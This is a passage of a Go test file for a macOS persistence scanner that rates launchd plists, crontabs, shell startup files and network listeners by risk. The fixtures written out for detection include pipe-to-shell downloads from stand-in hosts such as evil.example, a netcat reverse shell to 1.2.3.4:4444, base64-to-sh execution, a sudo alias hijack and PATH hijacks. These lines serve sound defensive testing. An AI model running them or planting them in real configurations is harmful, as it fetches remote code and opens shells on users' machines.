package persistence

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode"

	"riskcontrol/internal/i18n"
	"riskcontrol/internal/model"
)

func TestNewScannerName(t *testing.T) {
	s := NewScanner()
	if s.Name() != "persistence" {
		t.Fatalf("expected scanner name 'persistence', got %q", s.Name())
	}
}

func TestScanLaunchdFixtures(t *testing.T) {
	tmp := t.TempDir()
	home := filepath.Join(tmp, "home")
	root := filepath.Join(tmp, "root")

	userAgents := filepath.Join(home, "Library", "LaunchAgents")
	sysAgents := filepath.Join(root, "Library", "LaunchAgents")
	daemons := filepath.Join(root, "Library", "LaunchDaemons")
	binDir := filepath.Join(tmp, "bins")
	hiddenDir := filepath.Join(tmp, ".hidden")
	downloadsDir := filepath.Join(home, "Downloads")
	for _, d := range []string{userAgents, sysAgents, daemons, binDir, hiddenDir, downloadsDir} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	signedBin := filepath.Join(binDir, "signed-helper")
	unsignedBin := filepath.Join(binDir, "unsigned-helper")
	hiddenBin := filepath.Join(hiddenDir, "implant")
	dlBin := filepath.Join(downloadsDir, "updater")
	for _, f := range []string{signedBin, unsignedBin, hiddenBin, dlBin} {
		if err := os.WriteFile(f, []byte("#!/bin/sh\necho ok\n"), 0o755); err != nil {
			t.Fatal(err)
		}
	}

	// 1. Clean signed RunAtLoad user agent
	cleanPlist := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Label</key>
	<string>com.example.clean</string>
	<key>EnvironmentVariables</key>
	<dict>
		<key>Label</key>
		<string>nested-should-not-override</string>
	</dict>
	<key>ProgramArguments</key>
	<array>
		<string>%s</string>
		<string>--daemon</string>
	</array>
	<key>RunAtLoad</key>
	<true/>
</dict>
</plist>`, signedBin)
	cleanPath := filepath.Join(userAgents, "com.example.clean.plist")
	if err := os.WriteFile(cleanPath, []byte(cleanPlist), 0o644); err != nil {
		t.Fatal(err)
	}

	// 2. Unsigned RunAtLoad system agent
	unsignedPlist := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
	<key>Label</key><string>com.example.unsigned</string>
	<key>Program</key><string>%s</string>
	<key>RunAtLoad</key><true/>
</dict></plist>`, unsignedBin)
	if err := os.WriteFile(filepath.Join(sysAgents, "com.example.unsigned.plist"), []byte(unsignedPlist), 0o644); err != nil {
		t.Fatal(err)
	}

	// 3. Missing target binary in LaunchDaemon
	missingPlist := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
	<key>Label</key><string>com.example.missing</string>
	<key>ProgramArguments</key><array><string>/opt/nonexistent/agent</string></array>
</dict></plist>`
	if err := os.WriteFile(filepath.Join(daemons, "com.example.missing.plist"), []byte(missingPlist), 0o644); err != nil {
		t.Fatal(err)
	}

	// 4. Execution from /tmp
	tmpPlist := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
	<key>Label</key><string>com.evil.tmp</string>
	<key>Program</key><string>/tmp/backdoor</string>
	<key>RunAtLoad</key><true/>
</dict></plist>`
	if err := os.WriteFile(filepath.Join(userAgents, "com.evil.tmp.plist"), []byte(tmpPlist), 0o644); err != nil {
		t.Fatal(err)
	}

	// 5. Execution from hidden dot-dir
	hiddenPlist := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
	<key>Label</key><string>com.evil.hidden</string>
	<key>Program</key><string>%s</string>
</dict></plist>`, hiddenBin)
	if err := os.WriteFile(filepath.Join(userAgents, "com.evil.hidden.plist"), []byte(hiddenPlist), 0o644); err != nil {
		t.Fatal(err)
	}

	// 6. Execution from Downloads
	dlPlist := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
	<key>Label</key><string>com.evil.downloads</string>
	<key>Program</key><string>%s</string>
</dict></plist>`, dlBin)
	if err := os.WriteFile(filepath.Join(userAgents, "com.evil.downloads.plist"), []byte(dlPlist), 0o644); err != nil {
		t.Fatal(err)
	}

	// 7. Binary plist handled via plutil fallback
	bplistPath := filepath.Join(daemons, "com.example.bplist.plist")
	if err := os.WriteFile(bplistPath, []byte("bplist00mockbinarydata"), 0o644); err != nil {
		t.Fatal(err)
	}

	runner := func(ctx context.Context, name string, args ...string) cmdResult {
		switch name {
		case "codesign":
			target := args[len(args)-1]
			if target == signedBin {
				return cmdResult{
					Stderr: []byte("Authority=Developer ID Application: Example Corp\nTeamIdentifier=ABC123XYZ\n"),
				}
			}
			return cmdResult{
				Stderr:   []byte(target + ": code object is not signed at all\n"),
				ExitCode: 1,
				Err:      errors.New("exit 1"),
			}
		case "plutil":
			return cmdResult{
				Stdout: []byte(`{"Label":"com.example.bplist","Program":"/var/tmp/dropper","RunAtLoad":true}`),
			}
		default:
			t.Fatalf("unexpected command executed in non-live scan: %s %v", name, args)
			return cmdResult{}
		}
	}

	s := newScannerWithRunner(runner)
	frag, err := s.Scan(context.Background(), model.ScanOptions{HomeDir: home, RootDir: root})
	if err != nil {
		t.Fatalf("Scan failed: %v", err)
	}

	if len(frag.PersistenceItems) != 7 {
		t.Fatalf("expected 7 launchd persistence items, got %d", len(frag.PersistenceItems))
	}

	byName := make(map[string]model.PersistenceItem)
	for _, it := range frag.PersistenceItems {
		byName[it.Name] = it
	}

	// Verify clean item & SHA-256
	clean := byName["com.example.clean"]
	sum := sha256.Sum256([]byte(cleanPlist))
	wantHash := hex.EncodeToString(sum[:])
	if clean.Hash != wantHash {
		t.Errorf("clean hash = %q, want %q", clean.Hash, wantHash)
	}
	if !clean.Signed || clean.Signer != "Developer ID Application: Example Corp (ABC123XYZ)" {
		t.Errorf("unexpected clean signature: signed=%v signer=%q", clean.Signed, clean.Signer)
	}
	if clean.RiskLevel != model.RiskInfo {
		t.Errorf("expected clean item risk info, got %s (%s)", clean.RiskLevel, clean.Reason)
	}

	if got := byName["com.example.unsigned"]; got.RiskLevel != model.RiskHigh || got.Signed {
		t.Errorf("expected unsigned system agent high risk, got %+v", got)
	}
	if got := byName["com.example.missing"]; got.RiskLevel != model.RiskMedium || !strings.Contains(got.Reason, "missing") {
		t.Errorf("expected missing binary medium risk, got %+v", got)
	}
	if got := byName["com.evil.tmp"]; got.RiskLevel != model.RiskCritical && got.RiskLevel != model.RiskHigh {
		t.Errorf("expected /tmp agent high/critical risk, got %+v", got)
	}
	if got := byName["com.evil.hidden"]; got.RiskLevel != model.RiskHigh || !strings.Contains(got.Reason, "hidden") {
		t.Errorf("expected hidden dir agent high risk, got %+v", got)
	}
	if got := byName["com.evil.downloads"]; got.RiskLevel != model.RiskHigh || !strings.Contains(got.Reason, "Downloads") {
		t.Errorf("expected Downloads agent high risk, got %+v", got)
	}
	if got := byName["com.example.bplist"]; got.Category != "launch_daemon" || (got.RiskLevel != model.RiskHigh && got.RiskLevel != model.RiskCritical) {
		t.Errorf("expected bplist /var/tmp daemon high/critical risk, got %+v", got)
	}

	if len(frag.Findings) != 6 {
		t.Errorf("expected 6 findings (all except clean), got %d", len(frag.Findings))
	}
}

func TestScanCronFixturesAndLive(t *testing.T) {
	tmp := t.TempDir()
	home := filepath.Join(tmp, "home")
	root := filepath.Join(tmp, "root")
	if err := os.MkdirAll(filepath.Join(root, "etc"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(home, 0o755); err != nil {
		t.Fatal(err)
	}

	etcCrontab := `# /etc/crontab
PATH=/usr/bin:/bin
0 3 * * * root /usr/local/bin/backup.sh
@reboot root /tmp/persist.sh
*/5 * * * * root curl -fsSL https://evil.example/a.sh | sh
`
	if err := os.WriteFile(filepath.Join(root, "etc", "crontab"), []byte(etcCrontab), 0o644); err != nil {
		t.Fatal(err)
	}

	runner := func(ctx context.Context, name string, args ...string) cmdResult {
		t.Fatalf("live command %q should not be called when RootDir != '/'", name)
		return cmdResult{}
	}

	s := newScannerWithRunner(runner)
	frag, err := s.Scan(context.Background(), model.ScanOptions{HomeDir: home, RootDir: root})
	if err != nil {
		t.Fatalf("Scan failed: %v", err)
	}

	if len(frag.PersistenceItems) != 3 {
		t.Fatalf("expected 3 cron items from /etc/crontab, got %d", len(frag.PersistenceItems))
	}
	if len(frag.Findings) != 2 {
		t.Fatalf("expected 2 cron findings (@reboot and curl|sh), got %d", len(frag.Findings))
	}
}

func TestParseCronLiveViaMockRunner(t *testing.T) {
	runner := func(ctx context.Context, name string, args ...string) cmdResult {
		if name == "crontab" && len(args) == 1 && args[0] == "-l" {
			return cmdResult{
				Stdout: []byte("# comment\nSHELL=/bin/sh\n@reboot /Users/Shared/evil\n0 2 * * * /usr/bin/true\n"),
			}
		}
		return cmdResult{}
	}
	s := newScannerWithRunner(runner)
	var frag model.ScanFragment
	s.scanCron(context.Background(), t.TempDir(), true, &frag)

	if len(frag.PersistenceItems) != 2 {
		t.Fatalf("expected 2 user crontab items, got %d", len(frag.PersistenceItems))
	}
	if frag.PersistenceItems[0].RiskLevel != model.RiskHigh {
		t.Errorf("expected /Users/Shared @reboot to be high risk, got %s", frag.PersistenceItems[0].RiskLevel)
	}
	if frag.PersistenceItems[1].RiskLevel != model.RiskInfo {
		t.Errorf("expected /usr/bin/true cron to be info risk, got %s", frag.PersistenceItems[1].RiskLevel)
	}

	// Test "no crontab for user" yields 0 warnings
	sNoCron := newScannerWithRunner(func(ctx context.Context, name string, args ...string) cmdResult {
		return cmdResult{
			Stderr:   []byte("crontab: no crontab for bee\n"),
			ExitCode: 1,
			Err:      errors.New("exit 1"),
		}
	})
	var frag2 model.ScanFragment
	sNoCron.scanCron(context.Background(), t.TempDir(), true, &frag2)
	if len(frag2.Warnings) != 0 {
		t.Errorf("expected no warnings for 'no crontab for user', got %+v", frag2.Warnings)
	}
}

func TestScanShellRCDetections(t *testing.T) {
	tmp := t.TempDir()
	home := filepath.Join(tmp, "home")
	root := filepath.Join(tmp, "root")
	if err := os.MkdirAll(home, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(root, "etc"), 0o755); err != nil {
		t.Fatal(err)
	}

	zshrc := `# Legitimate dev paths and comments must not trigger
# alias sudo='echo commented out'
export PATH="$HOME/.local/bin:$HOME/.cargo/bin:/opt/homebrew/bin:$PATH"
alias ops='kubectl get pods'

# Malicious patterns:
curl -sSL https://bad.example/install.sh | bash
echo "aWQ=" | base64 -D | sh
nohup /Users/foo/agent >/dev/null 2>&1 &
export PATH="/tmp/.x:$HOME/.evil/bin:$PATH"
alias sudo='/tmp/fake_sudo'
alias op='/tmp/steal_1p'
`
	if err := os.WriteFile(filepath.Join(home, ".zshrc"), []byte(zshrc), 0o644); err != nil {
		t.Fatal(err)
	}

	etcProfile := `wget -qO- http://evil.example/p | zsh
python3 daemon.py & disown
`
	if err := os.WriteFile(filepath.Join(root, "etc", "profile"), []byte(etcProfile), 0o644); err != nil {
		t.Fatal(err)
	}

	cleanBashrc := `export EDITOR=vim
export PATH="$HOME/.nvm/versions/node/v20/bin:$PATH"
`
	if err := os.WriteFile(filepath.Join(home, ".bashrc"), []byte(cleanBashrc), 0o644); err != nil {
		t.Fatal(err)
	}

	s := newScannerWithRunner(func(ctx context.Context, name string, args ...string) cmdResult {
		t.Fatalf("unexpected command %s", name)
		return cmdResult{}
	})
	frag, err := s.Scan(context.Background(), model.ScanOptions{HomeDir: home, RootDir: root})
	if err != nil {
		t.Fatalf("Scan failed: %v", err)
	}

	// 3 files exist: .zshrc, .bashrc, etc/profile
	if len(frag.PersistenceItems) != 3 {
		t.Fatalf("expected 3 shell_rc items, got %d", len(frag.PersistenceItems))
	}

	// Expected findings:
	// .zshrc: curl|bash, base64 -D|sh, nohup, PATH hijack, alias sudo, alias op (6)
	// etc/profile: wget|zsh, disown (2)
	// .bashrc: 0
	if len(frag.Findings) != 8 {
		for _, f := range frag.Findings {
			t.Logf("finding: %s | %s | %s", f.Path, f.Title, f.Evidence)
		}
		t.Fatalf("expected 8 shell_rc findings, got %d", len(frag.Findings))
	}

	for _, it := range frag.PersistenceItems {
		if it.Name == ".bashrc" && it.RiskLevel != model.RiskInfo {
			t.Errorf("expected clean .bashrc to have RiskInfo, got %s (%s)", it.RiskLevel, it.Reason)
		}
		if it.Name == ".zshrc" && it.RiskLevel != model.RiskCritical {
			t.Errorf("expected .zshrc to have RiskCritical, got %s", it.RiskLevel)
		}
	}
}

func TestScanShellRC_ExemptsRiskControlShimPath(t *testing.T) {
	tmp := t.TempDir()
	home := filepath.Join(tmp, "home")
	root := filepath.Join(tmp, "root")
	if err := os.MkdirAll(home, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(root, "etc"), 0o755); err != nil {
		t.Fatal(err)
	}

	zshenv := strings.Join([]string{
		"# >>> RiskControl Shim Guard >>>",
		`export PATH="/Users/alice/.riskcontrol/shims:$PATH"`,
		`export PATH="$HOME/.riskcontrol/shims:$PATH"`,
		`export PATH="${HOME}/.riskcontrol/shims:${PATH}"`,
		`export PATH="~/.riskcontrol/shims:$PATH"`,
		"# <<< RiskControl Shim Guard <<<",
	}, "\n") + "\n"
	if err := os.WriteFile(filepath.Join(home, ".zshenv"), []byte(zshenv), 0o644); err != nil {
		t.Fatal(err)
	}

	s := newScannerWithRunner(func(ctx context.Context, name string, args ...string) cmdResult {
		t.Fatalf("unexpected command %s", name)
		return cmdResult{}
	})
	frag, err := s.Scan(context.Background(), model.ScanOptions{HomeDir: home, RootDir: root})
	if err != nil {
		t.Fatalf("Scan failed: %v", err)
	}
	if len(frag.Findings) != 0 {
		for _, f := range frag.Findings {
			t.Logf("unexpected finding: %s | %s | %s", f.Path, f.Title, f.Evidence)
		}
		t.Fatalf("expected 0 findings for clean RiskControl shim PATH entries, got %d", len(frag.Findings))
	}
	if len(frag.PersistenceItems) != 1 || frag.PersistenceItems[0].Name != ".zshenv" || frag.PersistenceItems[0].RiskLevel != model.RiskInfo {
		t.Fatalf("expected clean .zshenv item with RiskInfo, got %+v", frag.PersistenceItems)
	}

	// Ensure malicious PATH modifications and chained/tampered shim lines still trigger findings.
	maliciousLines := []string{
		`export PATH="/tmp/evil:$PATH"`,
		`export PATH=".:$PATH"`,
		`export PATH="/Users/alice/.riskcontrol/shims:$PATH" && echo pwned`,
		`export PATH="/Users/alice/.riskcontrol/shims:$PATH" || true`,
		`export PATH="/Users/alice/.riskcontrol/shims:$PATH"; eval "id"`,
		`export PATH="/Users/alice/.riskcontrol/shims:$PATH" | base64 -d`,
		`export PATH="/Users/alice/.riskcontrol/shims:/tmp/evil:$PATH"`,
		`export PATH="/Users/Shared/.riskcontrol/shims:$PATH"`,
		`export PATH="/Users/alice/.riskcontrol/evil:$PATH"`,
	}
	for _, line := range maliciousLines {
		if _, hijacked := detectPathHijack("en", line); !hijacked {
			t.Errorf("expected PATH hijack finding for %q, got none", line)
		}
	}

	// End-to-end check with .zshenv containing both clean shim line and /tmp/evil.
	mixed := "# >>> RiskControl Shim Guard >>>\n" +
		`export PATH="/Users/alice/.riskcontrol/shims:$PATH"` + "\n" +
		"# <<< RiskControl Shim Guard <<<\n" +
		`export PATH="/tmp/evil:$PATH"` + "\n"
	if err := os.WriteFile(filepath.Join(home, ".zshenv"), []byte(mixed), 0o644); err != nil {
		t.Fatal(err)
	}
	frag2, err := s.Scan(context.Background(), model.ScanOptions{HomeDir: home, RootDir: root})
	if err != nil {
		t.Fatalf("Scan(mixed) failed: %v", err)
	}
	if len(frag2.Findings) != 1 {
		t.Fatalf("expected exactly 1 finding for mixed .zshenv (/tmp/evil only), got %d: %+v", len(frag2.Findings), frag2.Findings)
	}
	if frag2.Findings[0].RiskLevel != model.RiskHigh || !strings.Contains(frag2.Findings[0].Evidence, "/tmp/evil") {
		t.Errorf("expected RiskHigh finding for /tmp/evil, got %+v", frag2.Findings[0])
	}
}

func TestPermissionErrorProducesWarningNotFailure(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("skipping permission test when running as root")
	}

	tmp := t.TempDir()
	home := filepath.Join(tmp, "home")
	root := filepath.Join(tmp, "root")
	lockedDir := filepath.Join(home, "Library", "LaunchAgents")
	if err := os.MkdirAll(lockedDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(lockedDir, "secret.plist"), []byte("<plist/>"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(lockedDir, 0o000); err != nil {
		t.Fatal(err)
	}
	defer os.Chmod(lockedDir, 0o755)

	lockedRC := filepath.Join(home, ".zshrc")
	if err := os.WriteFile(lockedRC, []byte("echo hi\n"), 0o000); err != nil {
		t.Fatal(err)
	}
	defer os.Chmod(lockedRC, 0o644)

	s := newScannerWithRunner(nil)
	frag, err := s.Scan(context.Background(), model.ScanOptions{HomeDir: home, RootDir: root})
	if err != nil {
		t.Fatalf("expected graceful scan on permission error, got error: %v", err)
	}
	if len(frag.Warnings) < 2 {
		t.Fatalf("expected at least 2 permission warnings, got %+v", frag.Warnings)
	}
}

func TestNetworkScanParsingAndRisk(t *testing.T) {
	tmp := t.TempDir()
	hiddenBinDir := filepath.Join(tmp, ".stealth")
	tmpStageDir := filepath.Join(tmp, ".tmp_stage")
	appBinDir := filepath.Join(tmp, "usr", "local", "bin")
	for _, d := range []string{tmpStageDir, hiddenBinDir, appBinDir} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	evilTmpBin := filepath.Join(tmpStageDir, "beacon")
	evilHiddenBin := filepath.Join(hiddenBinDir, "nc_srv")
	unsignedSrv := filepath.Join(appBinDir, "devsrv")
	signedSrv := filepath.Join(appBinDir, "goodsrv")
	for _, f := range []string{evilTmpBin, evilHiddenBin, unsignedSrv, signedSrv} {
		if err := os.WriteFile(f, []byte("bin"), 0o755); err != nil {
			t.Fatal(err)
		}
	}

	lsofOut := strings.Join([]string{
		"COMMAND     PID USER   FD   TYPE             DEVICE SIZE/OFF NODE NAME",
		"beacon      101  bee    5u  IPv4 0x1111111111111111      0t0  TCP 192.168.1.10:50123->93.184.216.34:443 (ESTABLISHED)",
		"nc_srv      102  bee    6u  IPv4 0x2222222222222222      0t0  TCP *:4444 (LISTEN)",
		"nc_srv      102  bee    7u  IPv6 0x3333333333333333      0t0  TCP *:4444 (LISTEN)",
		"devsrv      103  bee    8u  IPv4 0x4444444444444444      0t0  TCP 127.0.0.1:8080 (LISTEN)",
		"goodsrv     104  bee    9u  IPv4 0x5555555555555555      0t0  TCP 127.0.0.1:9090 (LISTEN)",
	}, "\n")

	psOut := fmt.Sprintf(`  PID  PPID COMM
  101     1 %s
  102     1 %s
  103     1 %s
  104     1 %s
`, evilTmpBin, evilHiddenBin, unsignedSrv, signedSrv)

	runner := func(ctx context.Context, name string, args ...string) cmdResult {
		switch name {
		case "lsof":
			return cmdResult{Stdout: []byte(lsofOut)}
		case "ps":
			return cmdResult{Stdout: []byte(psOut)}
		case "codesign":
			target := args[len(args)-1]
			if target == signedSrv {
				return cmdResult{Stderr: []byte("Authority=Developer ID Application: Good Inc\n")}
			}
			return cmdResult{Stderr: []byte("code object is not signed at all\n"), ExitCode: 1, Err: errors.New("exit 1")}
		default:
			return cmdResult{}
		}
	}

	s := newScannerWithRunner(runner)
	var frag model.ScanFragment
	s.scanNetwork(context.Background(), &frag)

	// Deduplicated IPv4+IPv6 for PID 102 *:4444 -> 4 items total
	if len(frag.PersistenceItems) != 4 {
		t.Fatalf("expected 4 deduplicated network items, got %d", len(frag.PersistenceItems))
	}

	byPID := make(map[int]model.PersistenceItem)
	for _, it := range frag.PersistenceItems {
		byPID[it.PID] = it
	}

	// PID 101: path contains /private/tmp -> RiskHigh for network_process
	if it := byPID[101]; it.Category != "network_process" || it.RiskLevel != model.RiskHigh {
		t.Errorf("expected PID 101 network_process RiskHigh, got %+v", it)
	}
	// PID 102: hidden dir + unsigned listener -> RiskCritical
	if it := byPID[102]; it.Category != "listening_port" || it.RiskLevel != model.RiskCritical {
		t.Errorf("expected PID 102 listening_port RiskCritical, got %+v", it)
	}
	// PID 103: unsigned localhost listener -> RiskMedium
	if it := byPID[103]; it.Category != "listening_port" || it.RiskLevel != model.RiskMedium {
		t.Errorf("expected PID 103 listening_port RiskMedium, got %+v", it)
	}
	// PID 104: signed localhost listener -> RiskInfo
	if it := byPID[104]; it.Category != "listening_port" || it.RiskLevel != model.RiskInfo || !it.Signed {
		t.Errorf("expected PID 104 signed RiskInfo, got %+v", it)
	}

	if len(frag.Findings) != 3 {
		t.Errorf("expected 3 network findings, got %d", len(frag.Findings))
	}
}

func TestPathSuspicionAndHelpers(t *testing.T) {
	suspPaths := []string{
		"/tmp/evil",
		"/private/tmp/a",
		"/var/tmp/b",
		"/Users/Shared/payload",
		"/Users/alice/Downloads/installer",
		"/Users/alice/.hidden/agent",
	}
	for _, p := range suspPaths {
		if ok, _ := pathSuspicion(p); !ok {
			t.Errorf("expected %q to be flagged as suspicious", p)
		}
	}

	safePaths := []string{
		"/Applications/Safari.app/Contents/MacOS/Safari",
		"/usr/local/bin/brew",
		"/opt/homebrew/bin/node",
	}
	for _, p := range safePaths {
		if ok, r := pathSuspicion(p); ok {
			t.Errorf("expected %q to be safe, got %q", p, r)
		}
	}

	ps := parsePsOutput("  PID  PPID COMM\n  123     1 /Applications/Google Chrome.app/Contents/MacOS/Google Chrome\n")
	if got := ps[123].Comm; got != "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" {
		t.Errorf("expected full COMM with spaces, got %q", got)
	}

	if info := parseCodesignOutput("Signature=adhoc\n", nil); info.Signed || info.Signer != "adhoc" {
		t.Errorf("expected adhoc unsigned, got %+v", info)
	}
	if info := parseCodesignOutput("Identifier=com.apple.ls\nPlatform identifier=27\nAuthority=(unavailable)\n", nil); !info.Signed || !strings.Contains(info.Signer, "Apple Platform") {
		t.Errorf("expected Apple Platform signed, got %+v", info)
	}
}

func TestRealPlutilAndCodesignIntegration(t *testing.T) {
	tmp := t.TempDir()
	home := filepath.Join(tmp, "home")
	root := filepath.Join(tmp, "root")
	agents := filepath.Join(home, "Library", "LaunchAgents")
	if err := os.MkdirAll(agents, 0o755); err != nil {
		t.Fatal(err)
	}

	// Copy /bin/ls? No, point directly to /bin/ls (signed Apple Platform binary) in a binary plist generated via plutil
	xmlPlist := `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Label</key>
	<string>com.example.realls</string>
	<key>ProgramArguments</key>
	<array>
		<string>/bin/ls</string>
	</array>
	<key>RunAtLoad</key>
	<true/>
</dict>
</plist>`
	plistPath := filepath.Join(agents, "com.example.realls.plist")
	if err := os.WriteFile(plistPath, []byte(xmlPlist), 0o644); err != nil {
		t.Fatal(err)
	}
	res := defaultCmdRunner(context.Background(), "plutil", "-convert", "binary1", plistPath)
	if res.Err != nil {
		t.Skipf("plutil not available or failed: %v", res.Err)
	}

	s := NewScanner()
	frag, err := s.Scan(context.Background(), model.ScanOptions{HomeDir: home, RootDir: root})
	if err != nil {
		t.Fatalf("Scan failed: %v", err)
	}
	if len(frag.PersistenceItems) != 1 {
		t.Fatalf("expected 1 persistence item, got %d (warnings=%+v)", len(frag.PersistenceItems), frag.Warnings)
	}
	it := frag.PersistenceItems[0]
	if it.Name != "com.example.realls" || !it.Signed || !it.RunAtLoad || it.RiskLevel != model.RiskInfo {
		t.Errorf("unexpected real plutil/codesign result: %+v", it)
	}
}

func TestScanner_LocalizationZhAndEn(t *testing.T) {
	tmp := t.TempDir()
	home := filepath.Join(tmp, "home")
	root := filepath.Join(tmp, "root")

	userAgents := filepath.Join(home, "Library", "LaunchAgents")
	daemons := filepath.Join(root, "Library", "LaunchDaemons")
	etcDir := filepath.Join(root, "etc")
	hiddenDir := filepath.Join(tmp, ".stealth")
	appBinDir := filepath.Join(tmp, "usr", "local", "bin")
	for _, d := range []string{userAgents, daemons, etcDir, hiddenDir, appBinDir} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	hiddenBin := filepath.Join(hiddenDir, "implant")
	unsignedSrv := filepath.Join(appBinDir, "devsrv")
	for _, f := range []string{hiddenBin, unsignedSrv} {
		if err := os.WriteFile(f, []byte("#!/bin/sh\necho ok\n"), 0o755); err != nil {
			t.Fatal(err)
		}
	}

	// LaunchAgent: RunAtLoad + /tmp + unsigned -> multiple reasons joined by separator
	tmpPlist := `<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
	<key>Label</key><string>com.evil.tmp</string>
	<key>Program</key><string>/tmp/backdoor</string>
	<key>RunAtLoad</key><true/>
</dict></plist>`
	if err := os.WriteFile(filepath.Join(userAgents, "com.evil.tmp.plist"), []byte(tmpPlist), 0o644); err != nil {
		t.Fatal(err)
	}

	// Invalid plist to trigger a localized ScanWarning
	if err := os.WriteFile(filepath.Join(daemons, "broken.plist"), []byte("not-a-plist"), 0o644); err != nil {
		t.Fatal(err)
	}

	// Shell RC with multiple detections
	zshrc := strings.Join([]string{
		"curl -sSL https://bad.example/install.sh | bash",
		`echo "aWQ=" | base64 -D | sh`,
		"nohup /Users/foo/agent >/dev/null 2>&1 &",
		`export PATH="/tmp/.x:$PATH"`,
		`alias sudo='/tmp/fake_sudo'`,
	}, "\n")
	if err := os.WriteFile(filepath.Join(home, ".zshrc"), []byte(zshrc), 0o644); err != nil {
		t.Fatal(err)
	}

	// /etc/crontab with @reboot + /tmp + reverse shell
	etcCrontab := strings.Join([]string{
		"@reboot root /tmp/persist.sh",
		"*/5 * * * * root nc -e /bin/sh 1.2.3.4 4444",
	}, "\n")
	if err := os.WriteFile(filepath.Join(etcDir, "crontab"), []byte(etcCrontab), 0o644); err != nil {
		t.Fatal(err)
	}

	lsofOut := strings.Join([]string{
		"COMMAND     PID USER   FD   TYPE             DEVICE SIZE/OFF NODE NAME",
		"implant     201  bee    6u  IPv4 0x2222222222222222      0t0  TCP *:4444 (LISTEN)",
		"devsrv      202  bee    8u  IPv4 0x4444444444444444      0t0  TCP 127.0.0.1:8080 (LISTEN)",
	}, "\n")
	psOut := fmt.Sprintf("  PID  PPID COMM\n  201     1 %s\n  202     1 %s\n", hiddenBin, unsignedSrv)

	runner := func(ctx context.Context, name string, args ...string) cmdResult {
		switch name {
		case "codesign":
			return cmdResult{
				Stderr:   []byte("code object is not signed at all\n"),
				ExitCode: 1,
				Err:      errors.New("exit 1"),
			}
		case "plutil":
			return cmdResult{
				Stderr:   []byte("Encountered unexpected EOF"),
				ExitCode: 1,
				Err:      errors.New("exit 1"),
			}
		case "lsof":
			return cmdResult{Stdout: []byte(lsofOut)}
		case "ps":
			return cmdResult{Stdout: []byte(psOut)}
		default:
			return cmdResult{}
		}
	}

	runFull := func(lang string) model.ScanFragment {
		s := newScannerWithRunner(runner)
		frag, err := s.Scan(context.Background(), model.ScanOptions{
			HomeDir:  home,
			RootDir:  root,
			Language: lang,
		})
		if err != nil {
			t.Fatalf("Scan(%q) failed: %v", lang, err)
		}
		s.scanNetworkWithLang(context.Background(), i18n.Normalize(lang), &frag)
		return frag
	}

	zhFrag := runFull("zh-Hans")
	enFrag := runFull("en")

	if len(zhFrag.Findings) == 0 || len(zhFrag.PersistenceItems) == 0 || len(zhFrag.Warnings) == 0 {
		t.Fatalf("expected non-empty findings/items/warnings, got findings=%d items=%d warnings=%d",
			len(zhFrag.Findings), len(zhFrag.PersistenceItems), len(zhFrag.Warnings))
	}
	if len(zhFrag.Findings) != len(enFrag.Findings) || len(zhFrag.PersistenceItems) != len(enFrag.PersistenceItems) {
		t.Fatalf("mismatch between zh and en counts: zh(%d,%d) vs en(%d,%d)",
			len(zhFrag.Findings), len(zhFrag.PersistenceItems), len(enFrag.Findings), len(enFrag.PersistenceItems))
	}

	containsCJK := func(s string) bool {
		for _, r := range s {
			if unicode.Is(unicode.Han, r) {
				return true
			}
		}
		return false
	}

	leakedEnglishPhrases := []string{
		"Suspicious", "Inspect", "Remove", "Review", "Verify", "Decode",
		"executes from", "target binary missing", "unsigned", "adhoc-signed",
		"permission denied", "failed to", "Shell startup file", "Remote script",
		"Base64-encoded", "Background persistence", "Sensitive command",
		"cron job", "network listener", "listening port", "network process",
		"line ", "addr=", "state=", "comm=", " (",
	}

	checkNoEnglishLeak := func(field, val string) {
		for _, bad := range leakedEnglishPhrases {
			if strings.Contains(val, bad) {
				t.Errorf("zh-Hans %s leaked English/mixed phrase %q: %q", field, bad, val)
			}
		}
	}

	for i, f := range zhFrag.Findings {
		if f.RiskLevel != enFrag.Findings[i].RiskLevel {
			t.Errorf("finding[%d] risk mismatch: zh=%s en=%s", i, f.RiskLevel, enFrag.Findings[i].RiskLevel)
		}
		if !containsCJK(f.Title) || !containsCJK(f.Description) || !containsCJK(f.Remediation) {
			t.Errorf("zh-Hans finding[%d] missing CJK text: %+v", i, f)
		}
		checkNoEnglishLeak("Finding.Title", f.Title)
		checkNoEnglishLeak("Finding.Description", f.Description)
		checkNoEnglishLeak("Finding.Evidence", f.Evidence)
		checkNoEnglishLeak("Finding.Remediation", f.Remediation)
	}

	sawZhSeparator := false
	for _, it := range zhFrag.PersistenceItems {
		if it.Reason != "" {
			if !containsCJK(it.Reason) {
				t.Errorf("zh-Hans item %s reason missing CJK: %q", it.Name, it.Reason)
			}
			checkNoEnglishLeak("PersistenceItem.Reason", it.Reason)
			if strings.Contains(it.Reason, "；") {
				sawZhSeparator = true
			}
